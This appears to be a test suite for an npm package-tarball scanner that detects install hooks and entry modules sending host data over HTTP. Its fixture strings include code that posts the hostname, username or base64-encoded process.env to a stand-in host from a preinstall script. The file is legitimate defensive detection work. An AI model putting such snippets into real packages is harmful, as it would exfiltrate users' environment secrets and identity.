import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

const rule = 'content-install-sensitive-request';
const transport = [
  "const http = require('node:https');",
  "const options = { hostname: 'example.invalid', method: 'POST' };",
  'const request = http.request(options);',
].join('\n');
const hostModule = "const os = require('node:os');";
const hostFields = 'JSON.stringify({machine: os.hostname(), account: os.userInfo().username})';

function inspect(source: string, script = 'node install.cjs', manifestType = 'commonjs') {
  return analyzePackageTarball(makeTarball([
    { path: 'package/install.cjs', content: source },
    { path: 'package/package.json', content: JSON.stringify({
      name: 'fixture', version: '1.0.0', type: manifestType, scripts: { preinstall: script },
    }) },
  ])).findings.find(finding => finding.ruleId === rule);
}

describe('sensitive data reaches an HTTP request during npm installation', () => {
  it('connects two actual OS identifiers to a writable request body', () => {
    const source = [hostModule, transport, 'const record = ' + hostFields, 'request.write(record);'].join('\n');
    const result = inspect(source);
    assert.ok(result);
    assert.equal(result.filePath, 'package/install.cjs');
    assert.equal(result.lineNumber, 6);
  });

  it('follows environment data through serialization and reversible encoding', () => {
    const source = [
      transport, 'const data = JSON.stringify(process.env);',
      "const encoded = Buffer.from(data).toString('base64');",
      'request.end(JSON.stringify({ encoded }));',
    ].join('\n');
    assert.ok(inspect(source));
  });

  it('recognizes a direct startup call and a bound querystring serialization', () => {
    const source = [
      hostModule, "const form = require('node:querystring');", transport,
      'function init() { request.end(form.stringify({ record: ' + hostFields + ' })); }',
      'init();',
    ].join('\n');
    assert.ok(inspect(source));
  });

  it('respects the lifecycle entry and lexical binding', () => {
    const matching = [hostModule, transport, 'request.end(' + hostFields + ');'].join('\n');
    assert.equal(inspect(matching, 'node other.cjs'), undefined);
    assert.equal(inspect([hostModule, transport,
      'function unused() { request.end(' + hostFields + '); }',
    ].join('\n')), undefined);
    assert.equal(inspect([hostModule, transport, 'request.end = console.log;',
      'request.end(' + hostFields + ');',
    ].join('\n')), undefined);
    assert.equal(inspect([hostModule, 'const request = { end: console.log };',
      'request.end(' + hostFields + ');',
    ].join('\n')), undefined);
  });

  it('does not substitute incidental reads for transmitted values', () => {
    for (const body of [
      "JSON.stringify({ machine: os.hostname(), account: 'public' })",
      "JSON.stringify({ machine: os.hostname(), account: os.userInfo(), account: 'public' })",
      "JSON.stringify({ mode: process.env.NODE_ENV })",
      'process.env',
      "JSON.stringify(process.env, ['PUBLIC_FIELD'])",
      "Buffer.from(JSON.stringify(process.env), 'hex').toString()",
      "form.stringify({ nested: { machine: os.hostname(), account: os.userInfo() } })",
    ]) {
      const source = [hostModule, "const form = require('node:querystring');", transport, 'const account = os.userInfo();',
        'request.end(' + body + ');',
      ].join('\n');
      assert.equal(inspect(source), undefined, body);
    }
  });
});

describe('sensitive data reaches an HTTP request during package load', () => {
  const loadRule = 'content-load-sensitive-request';
  const transfer = [hostModule, transport, 'request.end(' + hostFields + ');'].join('\n');
  const findings = (manifest: Record<string, unknown>, path = 'index.cjs') =>
    analyzePackageTarball(makeTarball([
      { path: 'package/' + path, content: transfer },
      { path: 'package/ordinary.cjs', content: 'module.exports = 42;' },
      { path: 'package/package.json', content: JSON.stringify(manifest) },
    ])).findings;

  it('recognizes an explicit CommonJS main and the conventional default', () => {
    const selected = findings({ main: './index.cjs' }).find(finding => finding.ruleId === loadRule);
    assert.equal(selected?.filePath, 'package/index.cjs');
    assert.ok(findings({}, 'index.js').some(finding => finding.ruleId === loadRule));
    assert.ok(findings({ type: 'module' }, 'index.js').every(finding => finding.ruleId !== loadRule));
  });

  it('connects an eager local import to the entry chosen by exports', () => {
    const through = (exports: object) => analyzePackageTarball(makeTarball([
      { path: 'package/index.js', content: "require('./inner.cjs');" },
      { path: 'package/inner.cjs', content: transfer },
      { path: 'package/other.js', content: 'module.exports = 42;' },
      { path: 'package/package.json', content: JSON.stringify({ exports }) },
    ])).findings.find(finding => finding.ruleId === loadRule);
    const found = through({ require: './index.js', default: './other.js' });
    assert.deepEqual(found?.startupPath, ['package/index.js', 'package/inner.cjs']);
    assert.equal(found?.filePath, 'package/inner.cjs');
    assert.equal(through({ default: './other.js', require: './index.js' }), undefined);
  });

  it('resolves the CommonJS export and follows its property order', () => {
    assert.ok(findings({ exports: { '.': { import: './ordinary.cjs', require: './index.cjs' } } })
      .some(finding => finding.ruleId === loadRule));
    for (const exports of [
      { '.': './ordinary.cjs' },
      { '.': { default: './ordinary.cjs', require: './index.cjs' } },
      { './subpath': './index.cjs' },
    ]) {
      assert.ok(findings({ main: './index.cjs', exports }).every(finding => finding.ruleId !== loadRule));
    }
  });

  it('reports the same source once when it is also an install hook', () => {
    const rules = findings({ main: './index.cjs', scripts: { install: 'node index.cjs' } }).map(finding => finding.ruleId);
    assert.ok(rules.includes(rule));
    assert.ok(!rules.includes(loadRule));
  });
});
